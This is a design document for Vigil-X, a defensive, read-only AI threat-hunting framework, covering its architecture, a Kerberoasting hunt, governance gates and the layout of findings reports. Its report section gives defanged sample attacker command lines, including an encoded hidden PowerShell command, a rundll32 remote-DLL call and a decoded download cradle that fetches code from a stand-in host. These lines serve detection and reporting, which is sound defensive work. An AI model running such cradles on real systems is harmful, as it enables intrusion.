# Vigil-X — Autonomous Threat-Hunting Framework

**The blue-team mirror of ARTEX.** Where ARTEX is an AI that *attacks* a target end-to-end, Vigil-X is an AI that *hunts* an environment end-to-end: it turns a hypothesis into queries, runs them **read-only** against your telemetry, binds every finding to the raw events that prove it, and proposes new detections — with a human in the loop for anything that changes state.

> Status: **design document / blueprint.** This is a project spec you can build from, not shipped software.

---

## 1. The one-paragraph idea

A **planner** takes a hunting hypothesis ("is anyone Kerberoasting our domain?"), breaks it into concrete investigative steps, and **hunt workers** execute those steps as *read-only* queries against your SIEM/EDR/data lake. Results flow back into two linked graphs — an **environment graph** (what exists and what telemetry you have) and an **investigation graph** (what you asked, what came back, and what it proved). Every finding is bound to the raw log events behind it, every "clean" records what was actually checked, and the system tracks **ATT&CK coverage** so "are we covered?" becomes a number. It never takes a response action on its own.

---

## 2. Design principles (non-negotiable)

```
1. READ-ONLY BY DEFAULT     queries only; any state change (isolate host,
                            disable account) is approval-gated, never automatic.
2. EVIDENCE OR IT DIDN'T    a finding is "verified" only when bound to the exact
   HAPPEN                   raw events; the AI cites, it never asserts.
3. HYPOTHESIS-DRIVEN        every hunt starts from ATT&CK / threat intel / an
                            anomaly — not "look at everything."
4. COVERAGE IS TRUTH        "we found nothing" counts only if we know WHAT data
                            was checked; gaps are first-class findings.
5. TREAT TELEMETRY AS DATA  logs are attacker-influenced; a log field can carry a
                            prompt-injection payload. Frame all tool output as
                            data, never instructions.
6. PRIVACY BY DESIGN        logs hold PII/secrets; redact/tokenize before the LLM,
                            prefer self-hosted or privacy-reviewed models.
```

---

## 3. Architecture at a glance

```
                         Vigil-X SYSTEM MAP
 ┌──────────────────────────────────────────────────────────────────┐
 │  ORCHESTRATOR (the brain)                                          │
 │   ┌──────────┐    hypotheses    ┌──────────────┐                   │
 │   │ PLANNER  │ ───as intents──▶ │ HUNT QUEUE   │                   │
 │   │          │ ◀──findings───── │              │                   │
 │   └────┬─────┘                  └──────┬───────┘                   │
 │        │ reads coverage + graphs       │ one intent                │
 │        ▼                               ▼                           │
 │   ┌──────────────┐              ┌──────────────┐                   │
 │   │ TWO GRAPHS   │ ◀─writes──── │ HUNT WORKER  │ (many, concurrent)│
 │   │ env + invest.│              │ read-only    │                   │
 │   └──────────────┘              └──────┬───────┘                   │
 │                                        │ queries / enrichment      │
 ├────────────────────────────────────────┼──────────────────────────┤
 │  GOVERNANCE (brakes)                    │                          │
 │   read-only gate · PII redactor · query budget · approval gate     │
 │   prompt-injection boundary · audit log of every action            │
 ├────────────────────────────────────────┼──────────────────────────┤
 │  CONNECTORS (read-only)                 ▼                          │
 │   SIEM (XQL/KQL/SPL) · EDR · Velociraptor/osquery · data lake      │
 │   (DuckDB/Parquet) · identity logs · cloud audit · threat intel    │
 ├────────────────────────────────────────────────────────────────────┤
 │  OUTPUTS                                                           │
 │   evidence-bound findings · ATT&CK coverage map · auto-drafted     │
 │   Sigma/BIOC detections · human-readable reports · hunt packages   │
 └──────────────────────────────────────────────────────────────────┘
```

**Why a planner/worker split (same as ARTEX):** the planner reasons about *what to hunt next*; workers do *one narrow read-only job each* and stop. This bounds behavior, lets hunts run concurrently, and keeps the "thinking" separate from the "querying."

---

## 4. The two-graph model

Vigil-X separates **what your environment is** from **what this hunt has done** — the defensive inversion of ARTEX's asset/exploration graphs.

### Environment graph (shared across all hunts — the source of truth)
```
company → site → host ─┬─ identity (user / service account)
                       ├─ data source (which logs this host emits)
                       └─ role / sensitivity (is it a DC? crown jewel?)
```
- One deduplicated model of hosts, identities, crown jewels, **and which telemetry you actually collect**.
- Built by connectors + asset inventory, not invented by the LLM.

### Investigation graph (per hunt — the reasoning/evidence record)
```
hypothesis → query → observation → finding → recommendation
   edges:  decomposes / runs / yields / proves / mitigates
```

### Anchors link them (→ coverage)
```
Investigation graph               Environment graph
  hypothesis                        host (DC01)
   └─decomposes→ query ····anchor··→ data source (Security 4769)
        └─yields→ observation ·····→ identity (svc_sql)
           └─proves→ FINDING ·······→ host (DC01)   [Kerberoasting]
```
Anchoring findings/queries to assets + data sources is what powers the **coverage frontier**: *which hosts/techniques were actually tested, with what data, and what was found.*

---

## 5. The hunt loop (end to end)

```
        ┌───────────────────────────────────────────────────────────┐
        │                                                            │
        ▼                                                            │
  ① HYPOTHESIS        from ATT&CK technique / Unit 42-style intel /   │
     generation       anomaly / crown-jewel risk                     │
        │                                                            │
        ▼                                                            │
  ② DATA MAPPING      "Do we even have the telemetry for this?"       │
        │             NO ──▶ emit a COVERAGE-GAP finding, recommend   │
        │                    the data source, move on                 │
        ▼ yes                                                        │
  ③ QUERY GENERATION  LLM drafts read-only queries (stack-counting,   │
        │             long-tail, rarity) for the target backend       │
        ▼                                                            │
  ④ EXECUTE (worker)  run via connector · query budget enforced ·     │
        │             results redacted before returning to the model  │
        ▼                                                            │
  ⑤ ENRICH & TRIAGE   add asset role, user baseline, reputation;      │
        │             pivot across endpoint/identity/network          │
        ▼                                                            │
  ⑥ VERDICT           incident → escalate (approval-gated)            │
        │             benign  → document WHAT was checked             │
        │             unsure  → hand to human                         │
        ▼                                                            │
  ⑦ OPERATIONALIZE    bind evidence · draft a Sigma/BIOC rule ·       │
        │             write the hunt package · update coverage ───────┘
        ▼
     (loop to the next hypothesis)
```

This is the §18 hunting loop from the handbook, automated — with the coverage check (②) and the evidence/detection output (⑦) as first-class, not afterthoughts.

---

## 6. Components ("chunks")

| Component | What it does |
|-----------|--------------|
| **Planner** | Sole hypothesis→intent generator; reads coverage + graphs; decides what to hunt next; keeps a per-hunt todolist so multi-step investigations advance in order |
| **Hunt workers** | Claim one intent, run read-only queries, write observations/findings back, stop. Concurrent. Never invent new directions. |
| **Hypothesis library** | Seeded from ATT&CK techniques, threat-intel reports, and your past incidents; each entry = technique + expected observable + data source + a query template |
| **Connectors** | Read-only adapters: SIEM (XQL/KQL/SPL), EDR API, Velociraptor/osquery, a DuckDB/Parquet lake, identity & cloud audit logs |
| **Enrichment** | Asset role, user/host baseline, geo/ASN, VT/OTX/AbuseIPDB reputation — cached, rate-limited |
| **Evidence store** | Immutable copies of the raw events behind each finding; a finding is `verified` only when bound to them |
| **Coverage frontier** | ATT&CK (and asset) coverage accounting; a hunt "completes" only at 0 uncovered cells or an analyst waiver |
| **Detection writer** | Converts a confirmed hunt into a draft **Sigma** rule (or Cortex BIOC / KQL) for review |
| **Governance gates** | Read-only enforcement, PII redaction, query budgets, approval gate for state-changing actions, full audit trail |
| **Report writer** | Analyst- and exec-facing write-ups; reusable hunt packages (hypothesis + query + baseline + triage). Renders each finding as a polished **PDF report** — tables, embedded charts/evidence images, UTC timestamps, and **masked/defanged IOCs** (see §11) |

---

## 7. Worked example — hunting Kerberoasting

```
① HYPOTHESIS   "An adversary is Kerberoasting service accounts."
                (ATT&CK T1558.003)
       │
② DATA MAP     need Security Event 4769. Do DCs forward it?  ✔ yes (env graph)
       │                                                     ✘ no → gap finding
③ QUERY        LLM drafts (backend = Splunk/XQL/KQL):
       │          index=wineventlog EventCode=4769
       │          TicketEncryptionType=0x17            ← RC4 = roastable
       │          | stats dc(ServiceName) AS spns count BY Account_Name
       │          | where spns > 5                     ← one acct, many SPNs
       ▼
④ EXECUTE      worker runs it (read-only), budget-checked;
       │        result rows redacted of PII before returning
       ▼
⑤ ENRICH       svc_sql requested 37 SPNs via RC4 in 4 min, off-hours,
       │        from a workstation (not its usual host) → highly suspicious
       │        pivot: did a logon with svc_sql follow? (cred cracked?)
       ▼
⑥ VERDICT      INCIDENT → escalate (approval-gated), attach timeline
       ▼
⑦ OUTPUT       • evidence: the 37 × 4769 events (bound, immutable)
               • draft Sigma rule: 4769 + 0x17 + SPN-count threshold
               • coverage: mark "Kerberoasting / DC01" tested = vulnerable
               • hunt package saved for re-run
```

---

## 8. ARTEX → Vigil-X mapping (so the design stays honest)

| ARTEX (offense) | Vigil-X (defense) |
|---|---|
| Planner decomposes an attack goal | Planner decomposes a hunt hypothesis |
| Workers run nmap/nuclei/sqlmap | Workers run read-only SIEM/EDR/osquery queries |
| Asset graph (target surface) | Environment graph (hosts/identities/**telemetry you have**) |
| Exploration graph (what was tried) | Investigation graph (hypothesis→query→evidence→finding) |
| Findings bound to captured HTTP traffic | Findings bound to raw log events/artifacts |
| Coverage = test every asset | Coverage = hunt every ATT&CK technique you have data for |
| Scope/target gate | Read-only + data-access + PII gate |
| Noise governor (rate-limit target) | Query-budget governor (don't melt the SIEM) |
| Recording MITM proxy (evidence) | Immutable evidence store |
| Untrusted-output boundary | Same — and more critical (logs are attacker-influenced) |
| Output: pentest report | Output: findings + ATT&CK coverage + **new detections** |

---

## 9. Safety & governance model

```
Every worker action passes through, in order:
  [1] READ-ONLY CHECK   reject anything that could change state
  [2] SCOPE CHECK       only approved data sources / indices
  [3] QUERY BUDGET      per-hunt token/row/time caps (protect the SIEM & LLM cost)
  [4] PII REDACTOR      tokenize emails, secrets, PANs before the model sees rows
  [5] AUDIT LOG         who/what/when, the exact query, decided_by: model|human
State-changing actions (isolate, disable, block) live BEHIND an APPROVAL GATE:
  the model may PROPOSE; only a human (or an explicit auto-approve policy) ACTS.
Untrusted-output boundary: every query result is wrapped in nonce-tagged markers
  so a malicious string in a log field cannot be read as an instruction.
```

---

## 10. Suggested tech stack

```
Agent loop     : Python (own loop, or an agent framework)
LLM            : API model, or self-hosted (Ollama) when data is sensitive
Graphs/state   : PostgreSQL (or SQLite to start)
Data lake      : DuckDB over Parquet (laptop scale) → Elastic/Splunk/Cortex for real
Query backends : XQL (Cortex), KQL (Sentinel/Defender), SPL (Splunk), osquery, Velociraptor
Detection out  : Sigma (convert to any backend), Cortex BIOC
Enrichment     : VirusTotal, OTX, AbuseIPDB, GeoIP, your asset inventory
Normalization  : OCSF / ECS schema for cross-source queries
UI (later)     : a simple web panel for hunts, findings, coverage, approvals
```

---

## 11. Output artifact — the Finding Report (PDF)

Every confirmed (or escalated) finding is rendered as a **self-contained PDF** so it can be attached to a ticket, emailed to a customer, or filed as evidence. The report generator takes the finding's investigation-graph node + bound evidence and produces a consistent, auditable document.

### What every report contains
```
1.  Header        title · finding ID · severity · confidence · status · report time (UTC)
2.  Exec summary  2–3 plain-English sentences: what, where, why it matters
3.  Timeline      a TABLE of key events, all timestamps in UTC (ISO-8601)
4.  Evidence      the exact raw events behind the finding (a cited table) + a chart/
                  process-tree image; "verified = cited, not asserted"
5.  Analysis      what happened, mapped to MITRE ATT&CK (tactic + technique ID)
6.  Command lines a TABLE of the suspicious/malicious command lines observed —
                  MASKED/DEFANGED — with why-flagged (LOLBin, encoding, parent) + ATT&CK
7.  Payload decode (conditional — only when encoded/obfuscated payloads are found) the
                  encoded blob and its DECODED result, with the decode steps; see below
8.  IOCs          a TABLE of indicators — ALL MASKED/DEFANGED (see rules below)
9.  Scope/impact  affected hosts/identities (sensitive names partially masked)
10. Recommend.    containment steps + a drafted detection (Sigma/BIOC)
11. Appendix      the exact query used · data sources · coverage note · hunt ID
```

### Design rules
- **Timestamps:** always **UTC, ISO-8601** (`2026-12-13T04:12:07Z`), with the source's local offset noted once. A relative column ("+0s, +18s…") helps readers follow the sequence.
- **Tables over prose** for timelines, IOCs, and affected assets — scannable and consistent.
- **Images / graphs:** embed, as vector (SVG→PDF), whichever fit the finding:
  - a **beaconing / periodicity timeline** — each C2 check-in plotted on a time axis with the measured interval + jitter and request-size consistency (shows *activity over intervals*, not just a count);
  - an **attack-path diagram** that "connects the dots" across **Internet → Perimeter → Endpoint → Internal** zones, with nodes (attacker/C2, gateway, host, servers) linked by labeled arrows;
  - a **MITRE ATT&CK mapping** — a tactic heat-strip (which tactics were observed) plus a technique table (tactic · technique ID · name · evidence);
  - process-tree / logon-graph snippets where relevant. Keep all legible in grayscale.
- **No raw secrets/PII:** internal usernames, tokens, and emails are **partially masked**; full values live only in the evidence store, accessible to authorized analysts.

### Report styling / branding (house style)
The report must look like a **formal, professional vendor report — clean and light, not a dark "glossy" theme.** Fixed house style:
- **Light layout:** white page background; the only solid-color block is a slim **navy header band** (`#143b66 → #0f2f53`) carrying the **Vigil-X logo** and bold **VIGIL-X** wordmark (with the `-X` in accent blue `#54b4f0`) plus a right-aligned document-control block (Report ID · Generated (UTC) · Version).
- **Blue as accent, never a flood:** soft blue section-header bars (`#eaf2fb` with a `#2b82d4` left rule), white KPI cards with a thin blue top border, navy table headers (`#143b66`, white text) with light zebra striping (`#f5f8fc`).
- **Structure, in order:** header band → classification strip ("Confidential — Internal Use Only") → title → **KPI strip** (Severity · Confidence · Primary ATT&CK · Status · First seen) → key-facts table → numbered sections → footer with document-control line.
- **Figures:** on light cards with pastel zone fills and white nodes (not dark); every figure gets a **"Figure N — …" caption** that cross-references the relevant section.
- **Typography:** clean sans (Segoe UI/Calibri), navy headings, generous whitespace; monospace only for IOCs, queries, hashes and IDs.
- Set `print-color-adjust: exact` so accent fills render in the PDF. Keep the palette and spacing consistent across every report so outputs are instantly recognizable as Vigil-X.
- **Command-lines section (§6):** a five-column table — `Time (UTC) · Process · Command line (masked) · Why flagged · ATT&CK` — with the command text in monospace and a short amber "defanged/masked" note above it.
- **Payload-decoding section (§7):** a **two-pane side-by-side layout** — an **amber-headed "Encoded input (truncated)"** pane (`#8a5a12` header) next to a **green-headed "Decoded output (defanged)"** pane (`#2e8b57` header), both monospace on a light panel — followed by a **"Decode steps"** line and a **"Yields"** line (revealed URL/TTP). Amber = raw/untrusted artifact, green = safe decoded result. This section renders only when an encoded payload exists.
- **Cross-references:** sections cite each other by number (e.g. the timeline and IOC rows point to "§7 decode"), so a reader can follow the loader → decoded cradle → C2 chain.

### IOC masking / defang convention (built in)
Reports are safe to share by default — indicators are **defanged** so they can't be clicked/executed, and sensitive values are **partially redacted**:
```
Domain   evil-c2.example.com      →  evil-c2[.]example[.]com
URL      http://x.com/gate.php    →  hxxp://x[.]com/gate[.]php
IPv4     185.220.101.45           →  185.220.xxx.xxx   (or 185[.]220[.]101[.]45 if full needed)
Email    bob.admin@corp.com       →  b******n@corp.com
Hash     <sha256>                 →  first 12 + last 4 chars (full in evidence store)
User     svc_sql_prod             →  svc_sql_****
Host     FIN-DC01                 →  FIN-DC01  (role shown; rename only if externally shared)
```
A single policy flag controls strictness: **internal** reports may show full IOCs; **external/customer** reports force full masking + defang. The masker runs on the *rendered* report, never storing unmasked values in the shareable file.

### Suspicious command lines (always, when present)
When the finding involves process execution, the report includes a **Command Lines** table listing each flagged command — **defanged and with sensitive paths/args masked** — alongside *why it was flagged* and its ATT&CK technique:
```
Process        Command line (masked/defanged)                  Why flagged           ATT&CK
powershell.exe powershell -nop -w hidden -enc SQBFAFgA…        encoded + hidden win   T1059.001
rundll32.exe   rundll32 hxxp://x[.]app/a,Start                 remote DLL, no args    T1218.011
cmd.exe        cmd /c copy \\FIN-WKS-2207\C$\…                 admin-share copy       T1021.002
```
Full argument strings (with real paths/hosts) remain only in the evidence store.

### Payload decoding / deobfuscation (conditional)
When an **encoded or obfuscated payload** is found (Base64, PowerShell `-enc`, gzip+Base64, char-code arrays, XOR, etc.), the report adds a **Decoding** section that shows, side by side, the **encoded input** (truncated + defanged) and the **decoded output** (defanged), plus the **decode steps** taken:
```
Encoded : powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA… (Base64 / UTF-16LE)
Steps   : 1) Base64-decode  2) UTF-16LE text  3) extract download cradle
Decoded : IEX (New-Object Net.WebClient).DownloadString('hxxps://cdn-sync[.]app/v1/s')
Yields  : stage-2 URL (new IOC) + TTP = fileless download cradle (T1059.001 / T1105)
```
Rules: any URL/host/IP revealed by decoding is **defanged** before display; decoding is performed on stored evidence in a safe context (never executed); the full decoded artifact is kept in the evidence store, and the report shows the relevant excerpt. This section is **omitted entirely** when no encoded payload is present.

---

## 12. Build it in phases (start narrow)

| Phase | Scope | Deliverable |
|-------|-------|-------------|
| **MVP** | 1 hypothesis → LLM writes 1 query → 1 data source (DuckDB) → you judge | a script that turns "hunt Kerberoasting" into a query + results |
| **v1** | hypothesis library (seed ATT&CK) + evidence binding + markdown report | findings that cite raw events; no hallucinated claims |
| **v2** | planner/worker loop + **ATT&CK coverage frontier** | "are we covered?" as a tracked number/heatmap |
| **v3** | enrichment tools + **Sigma auto-draft** from confirmed hunts | hunts that produce new detections |
| **v4** | human-in-the-loop response (isolate/disable), **approval-gated** | safe, supervised action |

**Rule of thumb:** ship Phase MVP on one technique with strong evidence before adding autonomy. The way these projects fail is trying to be fully autonomous on day one.

---

## 13. The hard parts (plan for these)

```
• Hallucinated findings  → evidence-binding + verbatim-cite rule (principle #2)
• Prompt injection       → untrusted-output boundary; telemetry is data, not orders
• False assurance        → every "clean" records exactly what data was checked
• Alert fatigue          → rank by rarity + asset sensitivity; suppress the mundane
• Data privacy           → redact/tokenize; self-host models for sensitive logs
• Query cost / SIEM load → budgets, caching, coalescing (ARTEX's noise-governor idea)
• Query correctness      → validate generated queries against a schema; dry-run first
• Trust & accountability → full audit log; model proposes, human decides on action
```

---

## 14. Why this is worth building

- It's the **defensive counterpart** to the autonomous-offense trend — and that category (AI SOC analyst / autonomous hunter) is where the industry is heading.
- It's a standout **portfolio project** for a threat-hunting / detection-engineering career — it demonstrates hunting methodology, detection engineering, data engineering, and responsible AI use in one artifact (ties directly to handbook project ideas #9 and #12).
- Even a narrow MVP is genuinely useful: it codifies your hunt playbooks into something repeatable, evidence-backed, and coverage-aware.

---

*Design document for a defensive, read-only autonomous threat-hunting framework. Architecture is modeled as the inverse of the open-source ARTEX pentest framework. Build and operate it only against telemetry from systems you are authorized to monitor, and keep a human in the loop for any action that changes system state.*
